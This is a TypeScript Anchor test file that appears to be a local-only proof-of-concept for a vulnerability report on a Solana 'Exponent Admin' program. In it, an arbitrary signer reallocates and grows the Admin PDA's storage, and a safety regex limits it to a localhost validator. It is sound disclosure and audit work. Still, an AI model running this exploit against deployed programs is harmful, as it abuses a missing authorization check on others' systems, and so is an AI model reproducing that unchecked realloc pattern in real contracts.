import * as anchor from "@coral-xyz/anchor";
import { Program } from "@coral-xyz/anchor";
import { assert } from "chai";
import {
  Keypair,
  PublicKey,
  SystemProgram,
  LAMPORTS_PER_SOL,
  Transaction,
} from "@solana/web3.js";

describe("Exponent Admin unauthorized realloc growth PoC - LOCAL ONLY", () => {
  const provider = anchor.AnchorProvider.env();
  anchor.setProvider(provider);

  const program = anchor.workspace.ExponentAdmin as Program;
  const programId = program.programId;

  const [adminPda] = PublicKey.findProgramAddressSync(
    [Buffer.from("admin")],
    programId
  );

  it("allows an arbitrary signer to increase Admin account allocation", async () => {
    // Safety guard: never run this PoC against devnet or mainnet.
    assert.match(
      provider.connection.rpcEndpoint,
      /^https?:\/\/(127\.0\.0\.1|localhost)(:\d+)?\/?$/,
      "SAFETY STOP: PoC is restricted to a local validator"
    );

    // Fresh local validator is required.
    await program.methods.initializeAdmin().accounts({
      adminAccount: adminPda,
      feePayer: provider.wallet.publicKey,
      systemProgram: SystemProgram.programId,
    }).rpc();

    const attacker = Keypair.generate();

    const airdropSig = await provider.connection.requestAirdrop(
      attacker.publicKey,
      LAMPORTS_PER_SOL
    );
    await provider.connection.confirmTransaction(airdropSig, "confirmed");

    const before = await provider.connection.getAccountInfo(adminPda);
    assert.isNotNull(before);

    const originalLength = before!.data.length;
    const originalData = Buffer.from(before!.data);
    const growth = 16;
    const targetLength = originalLength + growth;

    console.log("Original account length:", originalLength);
    console.log("Requested growth:", growth);
    console.log("Admin account owner:", before!.owner.toBase58());

    // Ensure the account remains rent-exempt after growing.
    const minimumBalance =
      await provider.connection.getMinimumBalanceForRentExemption(targetLength);

    const topUp = Math.max(0, minimumBalance - before!.lamports);

    if (topUp > 0) {
      const transfer = new Transaction().add(
        SystemProgram.transfer({
          fromPubkey: attacker.publicKey,
          toPubkey: adminPda,
          lamports: topUp,
        })
      );

      const transferSig = await provider.connection.sendTransaction(
        transfer,
        [attacker]
      );
      await provider.connection.confirmTransaction(transferSig, "confirmed");
    }

    // Arbitrary signer attempts to grow the Admin PDA.
    await program.methods.reallocAdmin(growth).accounts({
      signer: attacker.publicKey,
      adminAccount: adminPda,
      systemProgram: SystemProgram.programId,
    }).signers([attacker]).rpc();

    const after = await provider.connection.getAccountInfo(adminPda);
    assert.isNotNull(after);

    console.log("Account length after unauthorized realloc:", after!.data.length);

    assert.equal(
      after!.data.length,
      targetLength,
      "Admin account allocation did not grow by the requested amount"
    );

    // Existing serialized Admin state should remain readable.
    const adminState = await (program.account as any).admin.fetch(adminPda);
    assert.isNotNull(adminState);

    assert.deepEqual(
      after!.data.subarray(0, originalLength),
      originalData,
      "Existing Admin account bytes unexpectedly changed"
    );

    // Boundary check: the deployed instruction accepts additional_bytes: u16
    // and computes current_size + additional_bytes. Zero must be a no-op;
    // there is no negative/shrink input in this instruction's ABI.
    await program.methods.reallocAdmin(0).accounts({
      signer: attacker.publicKey,
      adminAccount: adminPda,
      systemProgram: SystemProgram.programId,
    }).signers([attacker]).rpc();

    const afterZero = await provider.connection.getAccountInfo(adminPda);
    assert.isNotNull(afterZero);
    assert.equal(
      afterZero!.data.length,
      targetLength,
      "Zero additional_bytes unexpectedly changed account allocation"
    );

    console.log("Unauthorized growth succeeded.");
    console.log("Zero-byte realloc was a no-op; shrink is not exposed by this ABI.");
    console.log("Existing Admin state remains deserializable.");
  });
});
